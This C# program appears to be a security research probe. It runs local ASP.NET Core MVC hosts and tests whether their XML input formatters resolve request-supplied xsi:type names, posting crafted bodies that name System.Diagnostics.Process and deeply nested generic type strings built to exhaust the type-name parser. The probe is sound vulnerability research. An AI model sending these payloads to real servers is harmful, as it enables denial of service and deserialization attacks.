// H16 (reflection/activation) — inert probe.
// Question: does a shipped ASP.NET Core MVC XML input formatter hand a request-supplied
// xsi:type type name to the unbounded CoreLib type-name parser (the Type.GetType primitive)?
// No network, no file IO, no secrets: local loopback only, one process, bounded inputs.
using System.Diagnostics;
using System.Reflection;
using System.Reflection.Metadata;
using System.Runtime.InteropServices;
using System.Runtime.Serialization;
using System.Text;
using System.Xml.Serialization;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Mvc.Formatters;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Hosting;
using Microsoft.Extensions.Logging;

static string Deep(int n)
{
    var s = new StringBuilder(48 + (n * 36));
    for (var i = 0; i < n; i++) s.Append("System.Collections.Generic.List`1[");
    s.Append("System.Int32");
    for (var i = 0; i < n; i++) s.Append(']');
    return s.ToString();
}

if (args.Contains("--control"))
{
    // Isolated arm: prove the CoreLib primitive is live on this exact runtime, without
    // printing the (enormous) resolved type name. May terminate the process on deep input;
    // the workflow marks this step continue-on-error so the measured arms are already recorded.
    var deep200c = Deep(200);
    var deep16000c = Deep(16000);
    Console.WriteLine($"CONTROL_ENV={RuntimeInformation.FrameworkDescription} MAXNODES_DEFAULT={new TypeNameParseOptions().MaxNodes}");
    foreach (var (label, name) in new[] { ("N200", deep200c), ("N16000", deep16000c) })
    {
        var sw = Stopwatch.StartNew();
        Type? t = null;
        Exception? ex = null;
        try { t = Type.GetType(name, throwOnError: false); } catch (Exception e) { ex = e; }
        sw.Stop();
        Console.WriteLine($"CONTROL GETTYPE {label} len={name.Length} ms={sw.ElapsedMilliseconds} resolved={t != null} ex={ex?.GetType().Name ?? "-"}");
    }
    var sw2 = Stopwatch.StartNew();
    try
    {
        _ = TypeName.Parse(deep200c.AsSpan(), new TypeNameParseOptions { MaxNodes = 20 });
        sw2.Stop();
        Console.WriteLine($"CONTROL TYPENAME_PARSE N200 ms={sw2.ElapsedMilliseconds} result=parsed");
    }
    catch (Exception e)
    {
        sw2.Stop();
        Console.WriteLine($"CONTROL TYPENAME_PARSE N200 ms={sw2.ElapsedMilliseconds} ex={e.GetType().Name} msg={e.Message}");
    }
    Console.WriteLine("CONTROL=DONE");
    return;
}

Console.WriteLine("=== ENVIRONMENT ===");
Console.WriteLine($"FRAMEWORK={RuntimeInformation.FrameworkDescription}");
Console.WriteLine($"ENV_VERSION={Environment.Version}");
Console.WriteLine($"OS={RuntimeInformation.OSDescription}");
Console.WriteLine($"ASPNETCORE_BUILDER_VER={typeof(WebApplication).Assembly.GetName().Version}");
Console.WriteLine($"MVC_FORMATTERS_XML_VER={typeof(XmlSerializerInputFormatter).Assembly.GetName().Version}");
Console.WriteLine($"CORE_DESCR={typeof(object).Assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion}");
Console.WriteLine($"TYPENAME_MAXNODES_DEFAULT={new TypeNameParseOptions().MaxNodes}");

var deep200 = Deep(200);
var deep16000 = Deep(16000);
Console.WriteLine($"DEEP_N200_LEN={deep200.Length} DEEP_N16000_LEN={deep16000.Length}");

var xmlApp = Build(5081, useDataContract: false);
var dcApp = Build(5082, useDataContract: true);
await xmlApp.StartAsync();
await dcApp.StartAsync();
Console.WriteLine($"HOSTS_STARTED xml={xmlApp.Urls.First()} dc={dcApp.Urls.First()}");

using var http = new HttpClient { Timeout = TimeSpan.FromSeconds(60) };

async Task Post(string label, int port, string path, string body)
{
    var sw = Stopwatch.StartNew();
    HttpResponseMessage? resp = null;
    var text = "";
    try
    {
        using var content = new StringContent(body, Encoding.UTF8, "application/xml");
        resp = await http.PostAsync($"http://127.0.0.1:{port}{path}", content);
        text = await resp.Content.ReadAsStringAsync();
    }
    catch (Exception e)
    {
        sw.Stop();
        Console.WriteLine($"ARM {label} port={port} EXCEPTION={e.GetType().Name}:{e.Message} ms={sw.ElapsedMilliseconds}");
        return;
    }
    sw.Stop();
    text = text.Replace("\r", " ").Replace("\n", " ");
    if (text.Length > 200) text = text[..200];
    Console.WriteLine($"ARM {label} port={port} status={(int)resp.StatusCode} ms={sw.ElapsedMilliseconds} body={text}");
}

const string xsi = "http://www.w3.org/2001/XMLSchema-instance";

Console.WriteLine("=== XMLSERIALIZER FORMATTER (Microsoft.AspNetCore.Mvc.Formatters.Xml) ===");
await Post("A1_benign", 5081, "/xml/payload",
    "<payload xmlns=\"urn:probe\"><name>hi</name></payload>");
await Post("A2a_derived_unprefixed", 5081, "/xml/payload",
    $"<payload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"payloadDerived\"><name>hi</name><extra>e</extra></payload>");
await Post("A2b_derived_prefixed", 5081, "/xml/payload",
    $"<payload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xmlns:q1=\"urn:probe\" xsi:type=\"q1:payloadDerived\"><name>hi</name><extra>e</extra></payload>");
await Post("A3_process", 5081, "/xml/payload",
    $"<payload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"System.Diagnostics.Process\"><name>hi</name></payload>");
await Post("A4_deep_n200", 5081, "/xml/payload",
    $"<payload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"{deep200}\"><name>hi</name></payload>");
await Post("A5_deep_n16000", 5081, "/xml/payload",
    $"<payload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"{deep16000}\"><name>hi</name></payload>");
await Post("A6_narrow_derived", 5081, "/xml/narrow",
    $"<narrow xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"narrowDerived\"><name>x</name></narrow>");

Console.WriteLine("=== DATACONTRACT SERIALIZER FORMATTER (known-types allow-list) ===");
await Post("D1_benign", 5082, "/dc/payload",
    "<DcPayload xmlns=\"urn:probe\"><Name>hi</Name></DcPayload>");
await Post("D2_process", 5082, "/dc/payload",
    $"<DcPayload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"System.Diagnostics.Process\"><Name>hi</Name></DcPayload>");
await Post("D3_deep_n16000", 5082, "/dc/payload",
    $"<DcPayload xmlns=\"urn:probe\" xmlns:xsi=\"{xsi}\" xsi:type=\"{deep16000}\"><Name>hi</Name></DcPayload>");

await xmlApp.StopAsync();
await dcApp.StopAsync();
Console.WriteLine("H16XMLPROBE=DONE");

static WebApplication Build(int port, bool useDataContract)
{
    var builder = WebApplication.CreateBuilder(new WebApplicationOptions
    {
        Args = Array.Empty<string>(),
        ApplicationName = typeof(ProbeModels).Assembly.GetName().Name,
    });
    builder.Logging.ClearProviders();
    builder.Logging.SetMinimumLevel(LogLevel.Warning);
    builder.WebHost.UseUrls($"http://127.0.0.1:{port}");

    var mvc = builder.Services.AddControllers();
    if (useDataContract)
    {
        mvc.AddXmlDataContractSerializerFormatters();
    }
    else
    {
        mvc.AddXmlSerializerFormatters();
    }

    var app = builder.Build();
    app.MapControllers();
    return app;
}

[ApiController]
public sealed class XmlProbeController : ControllerBase
{
    [HttpPost("/xml/payload")]
    public IActionResult Payload([FromBody] Payload model) =>
        Ok($"{model?.GetType().Name}:{model?.Name}:{model?.GetType().GetProperty("Extra")?.GetValue(model)}");

    [HttpPost("/xml/narrow")]
    public IActionResult Narrow([FromBody] Narrow model) => Ok($"{model?.GetType().Name}:{model?.Name}");
}

[ApiController]
public sealed class DcProbeController : ControllerBase
{
    [HttpPost("/dc/payload")]
    public IActionResult Payload([FromBody] DcPayload model) => Ok($"{model?.GetType().Name}:{model?.Name}");
}

public sealed class ProbeModels
{
}

[XmlRoot("payload", Namespace = "urn:probe")]
[XmlInclude(typeof(PayloadDerived))]
public class Payload
{
    [XmlElement("name", Namespace = "urn:probe")]
    public string? Name { get; set; }
}

[XmlType("payloadDerived", Namespace = "urn:probe")]
public class PayloadDerived : Payload
{
    [XmlElement("extra", Namespace = "urn:probe")]
    public string? Extra { get; set; }
}

[XmlRoot("narrow", Namespace = "urn:probe")]
public class Narrow
{
    [XmlElement("name", Namespace = "urn:probe")]
    public string? Name { get; set; }
}

// Exists in the assembly, never referenced by [XmlInclude] on Narrow: not in the serializer's allow-list.
[XmlType("narrowDerived", Namespace = "urn:probe")]
public class NarrowDerived : Narrow
{
}

[DataContract(Namespace = "urn:probe")]
public class DcPayload
{
    [DataMember(Order = 0)]
    public string? Name { get; set; }
}
